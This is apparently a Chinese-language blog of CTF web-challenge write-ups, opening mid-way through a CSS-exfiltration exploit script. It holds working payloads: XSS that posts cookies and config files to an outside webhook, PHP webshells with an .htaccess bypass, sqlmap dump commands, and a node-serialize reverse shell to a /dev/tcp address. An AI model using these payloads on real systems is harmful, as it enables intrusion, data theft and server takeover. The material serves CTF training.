            f'old_data="{old_data}", new_data="{curr_stage.data}"',
            flush=True
        )

        condition.notify_all()

    return ""

@app.route("/style/<stage>")
def style(stage):
    """
    远端浏览器会访问：
        /style/0
        /style/1
        /style/2
        ...

    但不是一访问就立刻返回对应 CSS，而是要等到：
        curr_stage.stage == 当前请求的 stage
    时才放行。

    这样可以避免浏览器并发请求多张样式表，导致阶段乱序。
    """
    try:
        want_stage = int(stage)
    except ValueError:
        print(f"[DEBUG] /style 收到非法 stage: {stage}", flush=True)
        return Response("/* invalid stage */", mimetype="text/css")

    print(
        f"[DEBUG] /style/{want_stage} 到达，当前 curr_stage.stage={curr_stage.stage}，开始等待",
        flush=True
    )

    with condition:
        ok = condition.wait_for(
            lambda: curr_stage.stage == want_stage,
            timeout=STYLE_WAIT_TIMEOUT
        )

        if not ok:
            print(
                f"[DEBUG] /style/{want_stage} 等待超时，当前 curr_stage.stage={curr_stage.stage}",
                flush=True
            )
            return Response("/* timeout waiting for stage */", mimetype="text/css")

        stylesheet = generate_stylesheet()

        print(
            f"[DEBUG] /style/{want_stage} 放行，当前前缀='{curr_stage.data}'，"
            f"返回样式表长度={len(stylesheet)}",
            flush=True
        )

    return Response(stylesheet, mimetype="text/css")

# =========================
# 主流程
# =========================

if __name__ == "__main__":
    # 生成注入 payload
    payload = generate_payload()
    print(f"[DEBUG] payload 长度: {len(payload)}", flush=True)
    print(f"[DEBUG] payload 内容: {payload}", flush=True)

    # 后台启动 Flask 服务
    # 用 daemon=True 没问题，但前提是主线程不能太快结束；
    # 所以下面会显式等待 curr_stage.data 达到 12 位。
    thread = Thread(
        target=lambda: app.run(port=PORT, debug=True, use_reloader=False),
        daemon=True
    )
    thread.start()

    # 稍等片刻，确保 Flask 已经监听成功
    time.sleep(1)

    session = requests.Session()

    # 第一步：触发远端访问带有 payload 的页面
    try:
        print("[DEBUG] 准备请求 /visit", flush=True)
        r1 = session.get(
            f"{target_url}/visit",
            params={"ad": payload},
            timeout=HTTP_TIMEOUT
        )
        print(
            f"[DEBUG] /visit 返回: status={r1.status_code}, len={len(r1.text)}",
            flush=True
        )
        print(f"[DEBUG] /visit 响应前200字符: {r1.text[:200]!r}", flush=True)
    except RequestException as e:
        print(f"[ERROR] 请求 /visit 失败: {e}", flush=True)
        raise SystemExit(1)

    # 第二步：等待远端逐位触发 /capture，直到拿满 12 位
    print(
        f"[DEBUG] 开始等待 curr_stage.data 长度达到 {passwd_num}，当前='{curr_stage.data}'",
        flush=True
    )

    with condition:
        ok = condition.wait_for(
            lambda: len(curr_stage.data) >= passwd_num,
            timeout=OVERALL_WAIT_TIMEOUT
        )

    if not ok:
        print(
            f"[ERROR] 等待超时：{OVERALL_WAIT_TIMEOUT} 秒内未拿满 {passwd_num} 位。"
            f"当前 stage={curr_stage.stage}, data='{curr_stage.data}'",
            flush=True
        )
        raise SystemExit(1)

    print(
        f"[DEBUG] 已拿到完整 otp: '{curr_stage.data}', stage={curr_stage.stage}",
        flush=True
    )

    # 第三步：拿当前得到的 otp 去请求 /flag
    try:
        print("[DEBUG] 准备请求 /flag", flush=True)
        r2 = session.get(
            f"{target_url}/flag",
            params={"otp": curr_stage.data},
            timeout=HTTP_TIMEOUT
        )
        print(
            f"[DEBUG] /flag 返回: status={r2.status_code}, len={len(r2.text)}",
            flush=True
        )
        print(f"[DEBUG] /flag 响应前200字符: {r2.text[:200]!r}", flush=True)
    except RequestException as e:
        print(f"[ERROR] 请求 /flag 失败: {e}", flush=True)
        raise SystemExit(1)

    # 第四步：检查是否拿到 flag
    if "wctf{" in r2.text:
        print("[SUCCESS] 拿到 flag:", flush=True)
        print(r2.text, flush=True)
        raise SystemExit(0)
    else:
        print(
            f"[ERROR] 没有在响应中发现 flag。当前 otp='{curr_stage.data}'",
            flush=True
        )
        raise SystemExit(1)
```

本题考点：

利用 HTML 注入插入外链 CSS，通过属性前缀选择器和资源加载机制逐位外带输入框中的 secret，再结合本地 Flask + ngrok + 线程同步，完成一个多阶段、可自动化的 CSS Exfiltration 利用链。

## filter-madness

这道题属于php信息泄露，直接在phpinfo里面搜索flag即可，签到题

## charlottesweb

dirsearch扫描到一个/src，在网页源码里面也有提示，访问/src得到：

```python
import flask

app = flask.Flask(__name__)

@app.route('/', methods=['GET'])
def index():
  return flask.send_file('index.html')

@app.route('/src', methods=['GET'])
def source():
  return flask.send_file('app.py')

@app.route('/super-secret-route-nobody-will-guess', methods=['PUT'])
def flag():
  return open('flag').read()
```

拿flag的路由在/super-secret-route-nobody-will-guess,要使用PUT方法，直接抓包然后修改即可

![image-20260410210245283](./images/10.webp)

## zombie-101

这个挑战是一个经典的”窃取管理员 cookie”挑战。

网页源码是：

```javascript
<!DOCTYPE html>
<html>
<head>
    <title>Zombie Fan Page</title>
</head>
<body>
<p>Welcome to the Zombie fan page!</p>
<form method="get" action="/zombie">
    <label for="show">Tell us your favorite zombie show:</label><br>
    <input type="text" id="show" name="show"><br><br>
    <input type="submit" value="Submit">
</form>
<br/>
<br/>
<br/>
<form method="get" action="/visit">
    <label for="url">Give us a URL to a cool zombie page and our admin will check it out:</label><br>
    <input type="text" id="url" name="url"><br><br>
    <input type="submit" value="Submit">
</form>
</body>
</html>
```

得知有/zombie，而且是get请求。/visit 也是get方法

/zombie对应：告诉我们你最喜欢的僵尸节目，然后可以提交

```js
app.get('/zombie', function(req, res) {
    const show = req.query.show
    if (!show) {
        res.send('Hmmmm, you did not mention a show')
        return
    }

    const rating = Math.floor(Math.random() * 3)
    let blurb
    switch (rating) {
        case 2:
            blurb = `Wow, we really liked ${show} too!`
            break;
        case 1:
            blurb = `Yeah, ${show} was ok... I guess.`
            break;
        case 0:
            blurb = `Sorry, ${show} was horrible.`
            break;
    }
    res.send(blurb)
})
```

从对代码的审计我们得知/zombie?show=xxx，后面传入的xxx会被拼接到网页，然后直接返回，这里存在反射型XSS。

尝试给第一个输入框来XSS：

```js
<script>alert(1)</script>
```

成功出现弹窗

/visit对应给我们一个酷炫的僵尸页面的网址，我们的管理员会查看它，也是提交

/visit第二个提交窗子的源码：

```js
const validateRequest = (req) => {
    const url = req.query.url
    if (!url) {
        return 'Hmmm, not seeing a URL. Please try again.'
    }

    let parsedURL
    try {
        parsedURL = new URL(url)
    }
    catch (e) {
        return 'Something is wrong with your url: ' + escape(e.message)
    }

    if (parsedURL.protocol !== 'http:' && parsedURL.protocol !== 'https:') {
        return 'Our admin is picky. Please provide a url with the http or https protocol.'
    }

    if (parsedURL.hostname !== req.hostname) {
        return `Please provide a url with a hostname of: ${escape(req.hostname)}  Hmmm, I guess that will restrict the submissions. TODO: Remove this restriction before the admin notices and we all get fired.`
    }

    return null
}
```

/bot.js:

```js
//bot.js
const zombie = require("zombie")

const browser = new zombie ({
    waitDuration: 5*1000,
    localAddress: 0 // without this, calls to localhost fail!
})

const httpOnly = process.argv[2] === 'true'
const hostname = process.argv[3]
const url = process.argv[4]

browser.setCookie({ name: 'flag', domain: hostname, path:'/', value: process.env.FLAG, httpOnly: httpOnly})

browser.visit(url, function() {
    console.log("Visited: ", url)
})
```

index.js存在一个debug路由：

```js
app.get('/debug', function(req, res) {
    if (config.allowDebug) {
        res.send({"remote-ip": req.socket.remoteAddress, ...req.headers})
    }
    else {
        res.send('sorry, debug endpoint is not enabled')
    }
})
```

```javascript
<script>fetch('/debug').then(r=>r.json()).then(j=>fetch('https://testhooks.org/d55a2682-1f89-4e19-8fd7-a34f6edef5d3',{method:'POST',body:j.cookie}))</script>
```

```javascript
http://49.232.142.230:15468/zombie?show=%3cscript%3efetch(%27%2fdebug%27).then(r%3d%3er.json()).then(j%3d%3efetch(%27https%3a%2f%2ftesthooks.org%2fd55a2682-1f89-4e19-8fd7-a34f6edef5d3%27%2c%7bmethod%3a%27POST%27%2cbody%3aj.cookie%7d))%3c%2fscript%3e
```

这道题最坑人的地方就是没有附件，所有操作都是基于代码审计来的，考察XSS向外部带数据

## zombie-201

这道题和上一题的答案适用，本质上第一题是基于代码审计得知/debug存在config数据，这道题过滤了正常页面访问得到的cookie，所以要访问/debug来获取数据

```js
http://49.232.142.230:14682/zombie?show=%3cscript%3efetch(%27%2fdebug%27).then(r%3d%3er.json()).then(j%3d%3efetch(%27https%3a%2f%2ftesthooks.org%2fd55a2682-1f89-4e19-8fd7-a34f6edef5d3%27%2c%7bmethod%3a%27POST%27%2cbody%3aj%7d))%3c%2fscript%3e
```

## zombie-301

Zombie 301的配置如下：

```json
{
  "flag": "wctf{redacted}",
  "httpOnly": true,
  "allowDebug": false
}
```

“allowDebug”: false意味着我们不能通过简单访问/debug来获得cookie。

相比zombie-101和zombie-201，本题的debug接口被关了,并且存在httponly。不过他存在管理员的浏览器缺陷，cookie会在headers中被带出,可以使用stringify强制将response（其中包括flag泄露的headers）转为json字符串，然后带出

```js
<script>fetch('/debug').then(r=>JSON.stringify(r)).then(d=>fetch('https://testhooks.org/d55a2682-1f89-4e19-8fd7-a34f6edef5d3',{method:'POST',body:d}))</script>
```

```js
http://49.232.142.230:12769/zombie?show=%3cscript%3efetch(%27%2fdebug%27).then(r%3d%3eJSON.stringify(r)).then(d%3d%3efetch(%27https%3a%2f%2ftesthooks.org%2fd55a2682-1f89-4e19-8fd7-a34f6edef5d3%27%2c%7bmethod%3a%27POST%27%2cbody%3ad%7d))%3c%2fscript%3e
```

返回数据如下

```bash
{"_stream":{"_readableState":{"objectMode":false,"highWaterMark":16384,"buffer":{"head":{"data":{"type":"Buffer","data":[115,111,114,114,121,44,32,100,101,98,117,103,32,101,110,100,112,111,105,110,116,32,105,115,32,110,111,116,32,101,110,97,98,108,101,100]},"next":null},"tail":{"data":{"type":"Buffer","data":[115,111,114,114,121,44,32,100,101,98,117,103,32,101,110,100,112,111,105,110,116,32,105,115,32,110,111,116,32,101,110,97,98,108,101,100]},"next":null},"length":1},"length":36,"pipes":[],"flowing":false,"ended":true,"endEmitted":false,"reading":false,"constructed":true,"sync":false,"needReadable":false,"emittedReadable":false,"readableListening":false,"resumeScheduled":false,"errorEmitted":false,"emitClose":true,"autoDestroy":true,"destroyed":false,"errored":null,"closed":false,"closeEmitted":false,"defaultEncoding":"utf8","awaitDrainWriters":null,"multiAwaitDrain":false,"readingMore":false,"dataEmitted":false,"decoder":null,"encoding":null},"_events":{},"_eventsCount":1,"_writableState":{"objectMode":false,"highWaterMark":16384,"finalCalled":true,"needDrain":false,"ending":true,"ended":true,"finished":true,"destroyed":false,"decodeStrings":true,"defaultEncoding":"utf8","length":0,"writing":false,"corked":0,"sync":false,"bufferProcessing":false,"writecb":null,"writelen":0,"afterWriteTickInfo":null,"buffered":[],"bufferedIndex":0,"allBuffers":true,"allNoop":true,"pendingcb":0,"constructed":true,"prefinished":true,"errorEmitted":false,"emitClose":true,"autoDestroy":true,"errored":null,"closed":false,"closeEmitted":false},"allowHalfOpen":true},"_bodyUsed":false,"body":null,"_url":"http://49.232.142.230:14744/debug","type":"default","status":200,"statusText":"OK","headers":{"_headers":[["x-powered-by","Express"],["content-type","text/html; charset=utf-8"],["content-length","36"],["etag","W/\"24-sXozm0jjdkvK2neTq7b1+pHKcrU\""],["date","Sat, 11 Apr 2026 04:29:37 GMT"],["connection","keep-alive"],["keep-alive","timeout=5"]]},"time":1775881777871,"request":{"_bodyUsed":false,"body":null,"url":"http://49.232.142.230:14744/debug","method":"GET","headers":{"_headers":[["user-agent","Mozilla/5.0 Chrome/10.0.613.0 Safari/534.15 Zombie.js/6.1.4"],["host","49.232.142.230:14744"],["cookie","flag=wctf{h0w-d1d-y0u-r34d-7h3-3nv-v4r-31831}"]]},"redirect":"follow","_redirectCount":0}}
```

[JSON.stringify() | 菜鸟教程](https://www.runoob.com/json/json-stringify.html)

## zombie-401

按照上一个题目的做法，没有得到回显：

```bash
{"_headers":[["user-agent","Mozilla/5.0 Chrome/10.0.613.0 Safari/534.15 Zombie.js/6.1.4"],["host","49.232.142.230:12769"],["cookie","flag=find-the-secret-flag"]]},"redirect":"follow","_redirectCount":0}}
```

“cookie”,”flag=find-the-secret-flag”意味着flag在别处，从前面的docker部署文件当中已经可知，flag被存进环境变量里，同时也被存进config.json里，而且cookie是从环境变量读取的，所以要拿到Flag只能去读config.json。但是不知道路径，所以，首先要从环境变量当中读取文件路径

基本的paylaod是：

```js
<script>fetch('/debug').then(r=>JSON.stringify(r)).then(d=>fetch('https://testhooks.org/d55a2682-1f89-4e19-8fd7-a34f6edef5d3',{method:'POST',body:d}))</script>
```

let url = “file:///proc/self/status”;

url = “file:///proc/” + pid + “/environ”;

```javascript
(async function() {{
    let url = "file:///proc/self/status";
    let response = await fetch(url);
    let content = await response.text();
    let pid = content.toString().split("\\n")[3].split("\\t")[1];

    url = "file:///proc/" + pid + "/environ";
    response = await fetch(url);
    content = await response.text();
    url = "file://" + content.split("\\u0000")[8].split("=")[1] + "/config.json"
    response = await fetch(url);
    content = await response.json();
    let flag = content["secret-flag"]

    await fetch("{bucket_url}?data=" + JSON.stringify(flag));
}})();
```

```js
<script>
    let url = "file:///proc/self/status";
    let response = await fetch(url);
    let b = JSON.stringfy(response);
    fetch('https://testhooks.org/d55a2682-1f89-4e19-8fd7-a34f6edef5d3',{method:'POST',body:b})
</script>
```

最后的脚本:

```python
import requests
from urllib.parse import quote_plus

webhook_url = "https://testhooks.org/d55a2682-1f89-4e19-8fd7-a34f6edef5d3"
base_url = "http://49.232.142.230:12682"
fist_rote = "/zombie?show="
second_rote = "/visit?url="

payload =f"""
<script>
(async function() {{
    try {{
        let url= "file:///proc/self/status"
        let response = await fetch(url);
        let content = await response.text();
        let pidLine = content.split("\\n").find(x => x.startsWith("Pid:"));
        let pid = pidLine.split(/\\s+/)[1];

        url = "file:///proc/" + pid + "/environ";
        response = await fetch(url);
        content = await response.text();
        let envVars = content.split("\\u0000");
        let pwdVar = envVars.find(x => x.startsWith("PWD="));
        if(!pwdVar) throw new Error("PWD not found");
        let pwd = pwdVar.split("=")[1];

        url = "file://"+pwd+"/config.json"
        response = await fetch(url);
        content = await response.text();

        await fetch("{webhook_url}", {{
            method: "POST",
            body: content
        }});

    }} catch (e) {{
        await fetch("{webhook_url}", {{
            method: "POST",
            body: "[ERR] " + String(e)
        }});
    }}
}})();
</script>
"""

target_url = base_url + second_rote + quote_plus(base_url + fist_rote + quote_plus(payload))
re = requests.get(target_url).text
print(re)
```

## just-work-type

描　　述:

> Login and just work type! > Use the following account: > username: zombo > password: zombo

登录之后提示，不是admin,抓包看了一下：

![image-20260412101519519](./images/11.webp)

解码一下cookie：

![image-20260412101538615](./images/12.webp)

看到admin是false，直接破解JWT的密钥然后修改admin为true即可。

使用脚本jwt-crack破解密钥即可([brendan-rius/c-jwt-cracker：Jwt 暴力破解器，用 C 语言编写](https://github.com/brendan-rius/c-jwt-cracker))

![image-20260412101740658](./images/13.webp)

得到密钥是123,去[JSON Web Tokens – jwt.io](https://www.jwt.io/)修改即可。

![image-20260412101832037](./images/14.webp)

## simple web app

抓包发现请求信息，从回显来看，返回了用户名和邮箱密码等。

![image-20260412104533928](./images/15.webp)

正常登录，修改请求体，获取全部信息，用以下请求体：

([graphdoc/introspection.graphql at gh-pages · 2fd/graphdoc](https://github.com/2fd/graphdoc/blob/gh-pages/introspection.graphql))

```bash
{"query":"\n    query IntrospectionQuery {\n      __schema {\n        \n        queryType { name }\n        mutationType { name }\n        subscriptionType { name }\n        types {\n          ...FullType\n        }\n        directives {\n          name\n          description\n          \n          locations\n          args {\n            ...InputValue\n          }\n        }\n      }\n    }\n\n    fragment FullType on __Type {\n      kind\n      name\n      description\n      \n      fields(includeDeprecated: true) {\n        name\n        description\n        args {\n          ...InputValue\n        }\n        type {\n          ...TypeRef\n        }\n        isDeprecated\n        deprecationReason\n      }\n      inputFields {\n        ...InputValue\n      }\n      interfaces {\n        ...TypeRef\n      }\n      enumValues(includeDeprecated: true) {\n        name\n        description\n        isDeprecated\n        deprecationReason\n      }\n      possibleTypes {\n        ...TypeRef\n      }\n    }\n\n    fragment InputValue on __InputValue {\n      name\n      description\n      type { ...TypeRef }\n      defaultValue\n      \n      \n    }\n\n    fragment TypeRef on __Type {\n      kind\n      name\n      ofType {\n        kind\n        name\n        ofType {\n          kind\n          name\n          ofType {\n            kind\n            name\n            ofType {\n              kind\n              name\n              ofType {\n                kind\n                name\n                ofType {\n                  kind\n                  name\n                  ofType {\n                    kind\n                    name\n                  }\n                }\n              }\n            }\n          }\n        }\n      }\n    }\n  ","variables":{},"operationName":"IntrospectionQuery"}
```

得到回显：

```bash
{
  "data": {
    "__schema": {
      "queryType": { "name": "Query" },
      "mutationType": { "name": "Mutation" },
      "subscriptionType": null,
      "types": [
        {
          "kind": "ENUM",
          "name": "Role",
          "description": null,
          "fields": null,
          "inputFields": null,
          "interfaces": null,
          "enumValues": [
            {
              "name": "ADMIN",
              "description": null,
              "isDeprecated": false,
              "deprecationReason": null
            },
            {
              "name": "USER",
              "description": null,
              "isDeprecated": false,
              "deprecationReason": null
            },
            {
              "name": "MODERATOR",
              "description": null,
              "isDeprecated": false,
              "deprecationReason": null
            }
          ],
          "possibleTypes": null
      .................................................
      .....
```

注意到有这一段：

```bash
 {
              "name": "ADMIN",
              "description": null,
              "isDeprecated": false,
              "deprecationReason": null
            },
            {
```

[2fd/graphdoc: Static page generator for documenting GraphQL Schema](https://github.com/2fd/graphdoc)

![image-20260413100412451](./images/16.webp)

```
{"query":"mutation {\n addUser(username:\"aaa\",password:\"bbb\",email:\"ccc\",role:ADMIN)\n}"}
```

```bash
{
"query" :
    "mutation {
    addUser(username:\"123\",password:\"123456\",email:\"12\",role"ADMIN)

    }

}
```

考察GraphQL注入

参考文献：

[018_Web安全攻防实战：GraphQL注入原理、攻击技术与全面防御策略深度指南-腾讯云开发者社区-腾讯云](https://cloud.tencent.com/developer/article/2589358)

([graphdoc/introspection.graphql at gh-pages · 2fd/graphdoc](https://github.com/2fd/graphdoc/blob/gh-pages/introspection.graphql))

## Upload 0

直接上传一句话木马即可：

```php
<?php @eval($_POST['cmd']); ?>
```

## Upload 1

上传图片木马，制作：

```bash
图片马:就是在图片中隐藏一句话木马。利用.htaccess等解析图片为PHP或者asp文件。达到执行图片内代码目的

制作方法:

文本方式打开,末尾粘贴一句话木马

cmd中 copy 1.jpg/b+2.php 3.jpg

/b是二进制形式打开
/a是ascii方式打开
看到有人说一定要把图片放前面,木马放后面才能成功,我亲自试了这两种制作方式(另一种图片放后面),均能成功连接,但是后者的一句话木马在文件开头,不推荐
16进制打开图片在末尾添加一句话木马。

ps

注意以下几点:

单纯的图片马并不能直接和蚁剑连接，
因为该文件依然是以image格式进行解析，
只有利用文件包含漏洞，才能成功利用该木马
所谓文件包含漏洞，是指在代码中引入其他文件作为php文件执行时，未对文件进行严格过滤，导致用户指定任意文件，都作为php文件解析执行。
```

然后抓包，减少图片的内容，主要保留文件头，然后改一下文件名后缀。

## Upload2

过滤了php后缀的文件。这题考的是.htaccess绕过（[CTFHub 文件上传-htaccess绕过_.htaccess绕过-CSDN博客](https://blog.csdn.net/mooyuan/article/details/151765861)）

**.htaccess可以通过修改Apache服务器配置，实现文件上传限制绕过，例如将非PHP文件解析为可执行脚本。**

创建一个.htaccess文件，修改添加内容为：

```bash
#define width 16
#define height 7
<FilesMatch \.jpg$>
SetHandler application/x-httpd-php
</FilesMatch>
```

上传之后，再上传一个包含一句话木马的图：

```bash
GIF89a; // 图片的文件头，用于欺骗简单的文件内容检查
<?php @eval($_POST['cmd']); ?> // 真正的一句话木马代码
```

攻击者访问他上传的“图片”文件：http://target.com/uploads/shell.jpg

服务器收到请求后，会先读取 uploads 目录下的 .htaccess 文件。

.htaccess 规则生效，服务器不再将 shell.jpg 视为图片，而是将其交给 PHP 引擎去解析。

PHP 引擎会成功解析 标签内的代码。

WebShell 被激活，攻击者就可以通过 cmd 参数执行任意系统命令，完全控制服务器。

## Virtual Shop

是简单的sql注入，直接用sqlmap即可，想手打也可以。

### 1. sqlmap 常用命令

| 操作 | 命令 |
| --- | --- |
| 检测注入 | `python sqlmap.py -u "url"` |
| 枚举所有数据库 | `python sqlmap.py -u "url" --dbs` |
| 获取当前数据库 | `python sqlmap.py -u "url" --current-db` |
| 获取当前用户 | `python sqlmap.py -u "url" --current-user` |
| 枚举表名 | `python sqlmap.py -u "url" -D 库名 --tables` |
| 枚举列名 | `python sqlmap.py -u "url" -D 库名 -T 表名 --columns` |
| 导出数据 | `python sqlmap.py -u "url" -D 库名 -T 表名 -C 列名 --dump` |
| 查询表条数 | `python sqlmap.py -u "url" --count -D 库名` |

### 2. sqlmap 高级命令

| 参数 | 功能 |
| --- | --- |
| `--sql-shell` | 交互式 SQL Shell |
| `--is-dba` | 检测当前用户是否为 DBA |
| `--os-shell` | 获取操作系统 Shell（提权） |
| `--batch` | 自动模式，跳过交互 |
| `--users` | 枚举所有数据库用户 |
| `--privileges` | 枚举用户权限 |

一开始直接查询数据库，提示是sqlite，然后也只有一个数据库，然后直接查询表：

```bash
 python sqlmap.py -u http://49.232.142.230:18066/filter?category=IT* --batch -tables
```

```bash
[19:17:58] [INFO] the back-end DBMS is SQLite
web application technology: Express
back-end DBMS: SQLite
[19:17:58] [INFO] fetching tables for database: 'SQLite_masterdb'
[19:17:58] [WARNING] reflective value(s) found and filtering out
<current>
[2 tables]
+----------+
| articles |
| users    |
+----------+
```

查询栏目：

```bash
 python sqlmap.py -u http://49.232.142.230:18066/filter?category=IT* --batch -T users --columns
```

```bash
[19:19:28] [INFO] the back-end DBMS is SQLite
web application technology: Express
back-end DBMS: SQLite
[19:19:28] [INFO] fetching columns for table 'users'
[19:19:29] [WARNING] reflective value(s) found and filtering out
Database: <current>
Table: users
[2 columns]
+----------+------+
| Column   | Type |
+----------+------+
| password | TEXT |
| username | TEXT |
+----------+------+
```

查看栏目的内容：

```bash
python sqlmap.py -u http://49.232.142.230:18066/filter?category=IT* --batch -T users -C password,username --dump
```

```bash
Database: <current>
Table: users
[1 entry]
+----------------------------------------------------------+----------+
| password                                                 | username |
+----------------------------------------------------------+----------+
| shellmates{Gg_b0Y_you_kNOW_w3ll_H0w_T0_uSe_uNiOn_4tTacK} | admin    |
+----------------------------------------------------------+----------+
```

## Virtual Shop2

步骤和上诉一样。

## Sparta

本体需要利用node反序列化RCE(CVE-2017-5941)

抓包发现cookie存在guest

![image-20260415201949965](./images/17.webp)

直接一手解码：

![image-20260415202056492](./images/18.webp)

破坏原来的数据(随便删除几个字符)之后再发包，出现了报错：

![image-20260415202159143](./images/19.webp)

```bash
SyntaxError: Unexpected end of JSON input
    at JSON.parse (<anonymous>)
    at Object.exports.unserialize (/home/node/app/node_modules/node-serialize/lib/serialize.js:62:16)
    at /home/node/app/server.js:28:25
    at Layer.handle [as handle_request] (/home/node/app/node_modules/express/lib/router/layer.js:95:5)
    at next (/home/node/app/node_modules/express/lib/router/route.js:144:13)
    at Route.dispatch (/home/node/app/node_modules/express/lib/router/route.js:114:3)
    at Layer.handle [as handle_request] (/home/node/app/node_modules/express/lib/router/layer.js:95:5)
    at /home/node/app/node_modules/express/lib/router/index.js:284:15
    at Function.process_params (/home/node/app/node_modules/express/lib/router/index.js:346:12)
    at next (/home/node/app/node_modules/express/lib/router/index.js:280:10)
```

serialize.js这个node的模块报错

CVE-2017-5941 漏洞出现在node-serialize模块0.0.4版本当中 反序列化时执行eval并且参数可控 存在RCE

[[春秋云镜]CVE-2017-5941-CSDN博客](https://blog.csdn.net/niubi707/article/details/128140210)

反弹Shell的payload:

```bash
_$$ND_FUNC$$_(function(){require('child_process').execSync('bash -c \"bash -i > /dev/tcp/xxx.xxx.xxx.xxx/3000 0>&1\"');})()
```

xxxxx是自己的服务器ip

```bash
_$$ND_FUNC$$_(function(){require('child_process').execSync('bash -c \"bash -i > /dev/tcp/82.158.224.241/9000 0>&1\"');})()
```

然后payload是：

仿造原来的格式，让node解析

```bash
{"rec":"_$$ND_FUNC$$_(function(){require('child_process').execSync('bash -c \"bash -i > /dev/tcp/82.158.224.241/9000 0>&1\"');})()"}
```

base64+url编码：

```bash
eyJyZWMiOiJfJCRORF9GVU5DJCRfKGZ1bmN0aW9uKCl7cmVxdWlyZSgnY2hpbGRfcHJvY2VzcycpLmV4ZWNTeW5jKCdiYXNoIC1jIFwiYmFzaCAtaSA%2bIC9kZXYvdGNwLzgyLjE1OC4yMjQuMjQxLzkwMDAgMD4mMVwiJyk7fSkoKSJ9Cg%3d%3d
```

接着，先在自己的机子上监听9000端口：

```bash
nc -lvnp 9000
```

发包：

![image-20260415220444874](./images/20.webp)

![image-20260415220500903](./images/21.webp)

## NUAACTF 2020 checkin

抓包：

```bash
<!--
                    _ooOoo_
                   o8888888o
                   88" . "88
                   (| -_- |)
                   O\  =  /O
                ____/`---'\____
              .'  \\|     |//  `.
             /  \\|||  :  |||//  \
            /  _||||| -:- |||||-  \
            |   | \\\  -  /// |   |
            | \_|  ''\---/''  |   |
            \  .-\__  `-`  ___/-. /
          ___`. .'  /--.--\  `. . __
       ."" '<  `.___\_<|>_/___.'  >'"".
      | | :  `- \`.;`\ _ /`;.`/ - ` : | |
      \  \ `-.   \_ __\ /__ _/   .-` /  /
 ======`-.____`-.___\_____/___.-`____.-'======
         'nuaactf{we1cOme_to_NuaAcTF}'
 ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
            佛祖保佑       永无BUG
```

## NUAACTF jwt

随便注册之后，抓包，抓取JWT值，然后用工具爆破密钥即可：

![image-20260416164520711](./images/22.webp)

拿抓包得到的JWT去爆破密钥：

[Bugku 靶场 Web 练习](https://grrchmy.cn/2026/04/16/bugku-ba-chang-web-lian-xi/)
<https://grrchmy.cn/2026/04/16/bugku-ba-chang-web-lian-xi/>

作者
:   清屿

发布于
:   2026年4月16日

更新于
:   2026年4月16日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#Bugku](https://grrchmy.cn/tag/bugku/)
[#Web](https://grrchmy.cn/tag/web/)
